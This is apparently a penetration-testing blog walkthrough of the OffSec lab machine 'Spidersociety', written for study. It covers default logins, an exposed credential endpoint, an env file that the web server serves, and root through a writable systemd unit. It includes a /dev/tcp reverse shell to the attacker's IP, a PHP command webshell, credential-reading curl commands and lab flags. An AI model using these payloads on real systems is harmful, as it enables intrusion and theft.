---
layout: post
title: "Offsec Proving Grounds - Spidersociety Walkthrough"
subtitle: "Intermediate Difficulty"
date: 2026-07-01
author: "May Azcarraga"
categories: [security, penetration-testing]
tags: [offsec, proving-grounds, linux, default-creds, ftp, credential-chain, systemd, privesc]
img: ":2026-07-01-spidersociety/Pasted-image-20260701231525.png"
image_viewer_on: true
image_lazy_loader_on: true
---

# Spidersociety — Proving Grounds

**Difficulty:** Easy
**OS:** Linux (Ubuntu 24.04)
**Tags:** web, ftp, default-creds, credential-chain, systemd-privesc, writable-service-file

---

## Overview

Spidersociety is a Linux box that teaches a tight credential-chaining pattern: each service leaks just enough information to unlock the next one, culminating in a writable systemd service file that executes as root. The intended path runs through an FTP-uploaded webshell to read a permission-restricted env file; a cleaner realization is that Apache itself — running as `www-data` — can serve that same file directly via HTTP, bypassing the need to drop a webshell entirely. From there, SSH credentials in the env file get you a user shell, and a writable `spiderbackup.service` owned by that same user closes out the box.

---

## Reconnaissance

### Port Scan

I started with my standard rustscan command to sweep all 65535 ports, then handed off to Nmap for service and script detection.

```bash
export ip=192.168.137.214
rustscan -a $ip --accessible -r 1-65535 --ulimit 5000 -- -A -sC -sV
```

Three ports came back open:

| Port | Service | Version |
|------|---------|---------|
| 22 | SSH | OpenSSH 9.6p1 Ubuntu |
| 80 | HTTP | Apache 2.4.58 — "Spider Society" |
| 2121 | FTP | vsftpd 3.0.5 |

Port 2121 is immediately worth noting — vsftpd on a non-standard port suggests the administrator deliberately shifted FTP off its default to reduce casual exposure, while still leaving it accessible. That often correlates with a "security through obscurity" mindset, which is worth probing. Port 80 gives us a web application to enumerate, and SSH on 22 is the likely destination if we recover credentials.

I confirmed anonymous FTP was denied before moving on to the web surface.

### Web Enumeration

The site at port 80 presented a static "Spider Society" landing page. I ran Gobuster to discover paths not linked from the homepage.

```bash
gobuster dir -u http://$ip -w /usr/share/wordlists/dirb/common.txt -t 10
```

![:img](:2026-07-01-spidersociety/Pasted-image-20260701231525.png)

Gobuster returned `/libspider` (301 redirect). The name is specific enough — "libspider" sounds like an internal library or application panel — that it warranted immediate manual inspection rather than continuing to enumerate the root.

```bash
curl -L http://$ip/libspider/
```

Navigating to `http://$ip/libspider/` in the browser revealed a **Spider Society Control Panel** login page backed by `login.php`. The form posts to `login.php` and on success redirects to `control-panel.php`.

---

## Vulnerability Identification

Three vulnerabilities are chained to achieve full compromise:

1. **Default credentials on the control panel** — the admin account was never reconfigured after deployment (CWE-521: Weak Password Requirements / CWE-1188: Insecure Default Initialization).
2. **Credential exposure via unauthenticated endpoint** — `fetch-credentials.php` returns plaintext FTP credentials in JSON. Any authenticated session can reach it, and the authentication itself is trivially bypassed via default creds.
3. **Writable systemd service file with `sudo restart` permission** — `spiderbackup.service` is owned by the `spidey` user, and `spidey` has passwordless `sudo` rights to restart it. Since systemd executes the service as root, overwriting `ExecStart` results in arbitrary command execution as root (CWE-732: Incorrect Permission Assignment for Critical Resource).

The pivot point between steps 2 and 3 is a hidden env file in the web root — permissions `r--------` owned by `www-data:www-data` — which contains the SSH credentials for `spidey`. The file cannot be read over FTP (FTP connects as `ss_ftpbckuser`, not `www-data`), but Apache serves it directly over HTTP because Apache runs as `www-data` and inherits read access. This is the key insight.

---

## Exploitation

### Step 1 — Default Credentials on /libspider/

I navigated to the login page and tried `admin:admin`. It worked.

![:img](:2026-07-01-spidersociety/Pasted-image-20260701232524.png)

This is significant not because default credentials are rare — they are common — but because it confirms the box was deployed without any hardening pass. That pattern often extends to other components, which shaped my expectation that further credentials would be easy to obtain once I had access to the panel.

After logging in, the control panel presented several buttons. Inspecting the page source, I found the "Communications" button sends a request to `fetch-credentials.php`.

![:img](:2026-07-01-spidersociety/Pasted-image-20260701232604.png)

### Step 2 — Extracting FTP Credentials from fetch-credentials.php

I visited `fetch-credentials.php` directly while authenticated:

```bash
curl -b 'PHPSESSID=<session_cookie>' http://$ip/libspider/fetch-credentials.php
```

The response returned FTP credentials in plaintext JSON:

```json
{
  "FTP_BACKUP_USER": "ss_ftpbckuser",
  "FTP_BACKUP_PASS": "ss_WeLoveSpiderSociety_From_Tech_Dept5937!"
}
```

Notice how this endpoint has no access control beyond the session check — it returns credentials to any logged-in user, regardless of their role. This is a textbook **Insecure Direct Object Reference** / broken access control pattern (CWE-284). In a real engagement, this kind of credential exposure would be a critical finding independent of what those credentials unlock.

### Step 3 — FTP Enumeration on Port 2121

I connected to FTP on port 2121 with the recovered credentials.

```bash
ftp $ip 2121
# Username: ss_ftpbckuser
# Password: ss_WeLoveSpiderSociety_From_Tech_Dept5937!
```

The FTP session dropped me directly into the web root — `/var/www/html`. This is the tell: the FTP server is not chrooted to a separate backup directory, it is serving the live web root. This means anything I can upload here is immediately web-accessible, and anything readable by the FTP process is browsable via FTP.

Listing the `libspider` directory revealed a file that stood out immediately:

```
ftp> cd libspider
ftp> ls -la
```

```
-r--------    1 33       33       168  Mar 29 12:42 .fuhfjkzbdsfuybefzmdbbzdcbhjzdbcukbdvbsdvuibdvnbdvenv
-rwxr-xr-x    1 0        0        5437 Mar 29 17:52 control-panel.php
-rwxr-xr-x    1 0        0        1389 Mar 29 12:42 fetch-credentials.php
...
```

Two observations: the filename is deliberately obfuscated (a common poor-man's security-through-obscurity trick for env files), and uid 33 maps to `www-data` on Debian/Ubuntu systems. The permissions are `r--------` — readable only by the owner, `www-data`. The FTP process authenticates as `ss_ftpbckuser`, not `www-data`, so:

```
ftp> get .fuhfjkzbdsfuybefzmdbbzdcbhjzdbcukbdvbsdvuibdvnbdvenv
550 Failed to open file.
```

Expected. The FTP process does not have the identity needed to read this file.

### Step 4 — Reading the Hidden Env File via Apache (Direct curl)

This is where the path diverges from the walkthrough. The standard approach is to upload a PHP webshell via FTP, execute it as `www-data`, and read the env file from within that shell. That works — but it is unnecessary.

Apache runs as `www-data`. The env file is readable by `www-data`. Apache will therefore serve it over HTTP to anyone who requests it by path — no shell required. The file is hidden from directory listings (`Options -Indexes` or simply no autoindex), but it is not protected by any `.htaccess` rule or authentication. Knowing the filename (discovered via FTP), I requested it directly:

```bash
curl http://192.168.137.214/libspider/.fuhfjkzbdsfuybefzmdbbzdcbhjzdbcukbdvbsdvuibdvnbdvenv
```

```
FTP_BACKUP_USER=ss_ftpbckuser
FTP_BACKUP_PASS=ss_WeLoveSpiderSociety_From_Tech_Dept5937!
DB_CONNECT_USER=spidey
DB_CONNECT_PASS=WithGreatPowerComesGreatSecurity99!
```

What this tells us is that the file's Unix permissions only control filesystem-level access — they say nothing about network-level access via a service running as the file's owner. The developer correctly restricted direct filesystem reads (nobody but `www-data` can `cat` this file on the system) but did not consider that the web server process *is* `www-data` and will happily serve the file over HTTP to anyone with the filename.

The credential chain now has a new link: DB credentials for `spidey`.

### Step 5 — SSH as spidey

With credentials recovered from the env file, I attempted SSH:

```bash
ssh spidey@192.168.137.214
# password: WithGreatPowerComesGreatSecurity99!
```

```
spidey@spidersociety:~$ id
uid=1001(spidey) gid=1001(spidey) groups=1001(spidey)
```

Foothold confirmed as `spidey`.

```bash
cat /home/spidey/local.txt
```

**local.txt:** `1a29ca9a13975052cc35b89039ac531f`

---

## Post-Exploitation

The first thing I checked after landing was sudo permissions and SUID binaries — the fastest paths to privilege escalation on a CTF-weight box.

```bash
sudo -l
```

```
User spidey may run the following commands on spidersociety:
    (ALL) NOPASSWD: /bin/systemctl restart spiderbackup.service
    (ALL) NOPASSWD: /bin/systemctl daemon-reload
    (ALL) !/bin/bash, !/bin/sh, !/bin/su, !/usr/bin/sudo
```

Two things stand out. First, `spidey` can restart `spiderbackup.service` and reload the systemd daemon without a password. Second, the deny list (`!/bin/bash`, `!/bin/sh`) tells me the administrator was *aware* that unrestricted sudo is dangerous and tried to block direct shell spawning — but they did not account for the fact that a writable service file achieves the same result indirectly.

```bash
ls -l /etc/systemd/system/spiderbackup.service
```

```
-rw-rw-r-- 1 spidey spidey 193 ...
```

The service file is owned by `spidey:spidey` with mode `664`. This is the misconfiguration. Systemd reads and executes service definitions as root, but the file controlling what gets executed is fully writable by the current user.

---

## Privilege Escalation

### Root via Writable systemd Service File

The mechanism: systemd runs services defined by their `.service` file. The `ExecStart` directive specifies what command runs when the service starts. If I control the file and can trigger a restart with `sudo`, I control what command runs as root.

I overwrote the service file with a reverse shell payload:

```bash
cat > /etc/systemd/system/spiderbackup.service << 'EOF'
[Unit]
Description=Spider Backup

[Service]
ExecStart=/bin/bash -c 'bash -i >& /dev/tcp/192.168.45.235/80 0>&1'

[Install]
WantedBy=multi-user.target
EOF
```

Then started a listener on the attack machine:

```bash
nc -lnvp 80
```

Then forced systemd to re-read the modified unit file and restarted the service:

```bash
sudo /bin/systemctl daemon-reload
sudo /bin/systemctl restart spiderbackup.service
```

`daemon-reload` is critical here — without it, systemd would restart the service using its cached version of the unit file, which still points to the original `ExecStart`. The `daemon-reload` flushes that cache and forces systemd to re-parse the file from disk. Once reloaded, `restart` triggers the new `ExecStart` as root.

The listener caught the connection:

```
connect to [192.168.45.235] from (UNKNOWN) [192.168.137.214] 56096
root@spidersociety:/# id
uid=0(root) gid=0(root) groups=0(root)
```

---

## Alternate Path — FTP Webshell Upload (Walkthrough Method)

The official walkthrough takes a different route to read the env file. Rather than requesting it via HTTP, it leverages the FTP server's write permissions to upload a PHP webshell to the web root, then uses the webshell to execute commands as `www-data` and read the env file from the filesystem.

The webshell:

```php
<html>
<body>
<form method="GET" name="<?php echo basename($_SERVER['PHP_SELF']); ?>">
<input type="TEXT" name="cmd" autofocus id="cmd" size="80">
<input type="SUBMIT" value="Execute">
</form>
<pre>
<?php
    if(isset($_GET['cmd']))
    {
        system($_GET['cmd'] . ' 2>&1');
    }
?>
</pre>
</body>
</html>
```

Upload via FTP:

```
ftp> put webshell.php
ftp> chmod 755 webshell.php
```

Execute commands via curl:

```bash
curl "http://$ip/webshell.php?cmd=cat+/var/www/html/libspider/.fuhfjkzbdsfuybefzmdbbzdcbhjzdbcukbdvbsdvuibdvnbdvenv"
```

This works — the webshell runs as `www-data`, which owns the env file, so the read succeeds. From there, the walkthrough escalates to a full reverse shell as `www-data` before pivoting to `spidey` via SSH.

The trade-off is clear: the webshell path writes a persistent artifact to the web root (a risk in real engagements), requires an extra reverse shell hop, and involves more steps. The direct `curl` approach is quieter, faster, and requires no uploads. In an exam context the direct path is preferable — fewer moving parts means fewer things to debug under time pressure.

---

## Proof

```bash
hostname && whoami && cat /root/proof.txt && ip a
```

```
spidersociety
root
2ced6b717ce56cbe6d2053502dee20d6

2: enp0s3: ... inet 192.168.137.214/24
```

**local.txt:** `1a29ca9a13975052cc35b89039ac531f`
**proof.txt:** `2ced6b717ce56cbe6d2053502dee20d6`

---

## What I Learned

**What worked well:**

- Recognizing that uid 33 (`www-data`) on the env file meant Apache could serve it over HTTP, without needing a webshell — this collapsed two steps into one `curl` command.
- Reading `sudo -l` output analytically rather than just looking for the word "NOPASSWD" — the deny list told me exactly what the admin was worried about, which pointed at the remaining attack surface.
- Checking file ownership on the service file immediately after spotting the `systemctl` sudo permission. Those two facts only become exploitable when seen together.

**What I got stuck on:**

- The FTP `550 Failed to open file` error is uninformative on its own. The key was correlating the uid (33) in the `ls -la` output with `www-data`, rather than assuming the file was simply inaccessible to everyone.

**Key takeaway:**

Unix file permissions control filesystem access for processes running as a given uid — they say nothing about what a service running as that same uid can expose over the network. An env file that is `r--------` owned by `www-data` is effectively world-readable if Apache will serve it.

---

## References

- vsftpd 3.0.5 — [https://security.appspot.com/vsftpd.html](https://security.appspot.com/vsftpd.html)
- CWE-521: Weak Password Requirements — [https://cwe.mitre.org/data/definitions/521.html](https://cwe.mitre.org/data/definitions/521.html)
- CWE-732: Incorrect Permission Assignment for Critical Resource — [https://cwe.mitre.org/data/definitions/732.html](https://cwe.mitre.org/data/definitions/732.html)
- CWE-284: Improper Access Control — [https://cwe.mitre.org/data/definitions/284.html](https://cwe.mitre.org/data/definitions/284.html)
- systemd service unit file reference — [https://www.freedesktop.org/software/systemd/man/latest/systemd.service.html](https://www.freedesktop.org/software/systemd/man/latest/systemd.service.html)
- GTFOBins — systemctl — [https://gtfobins.github.io/gtfobins/systemctl/](https://gtfobins.github.io/gtfobins/systemctl/)
- joswr1ght webshell — [https://gist.github.com/joswr1ght/22f40787de19d80d110b37fb79ac3985](https://gist.github.com/joswr1ght/22f40787de19d80d110b37fb79ac3985)
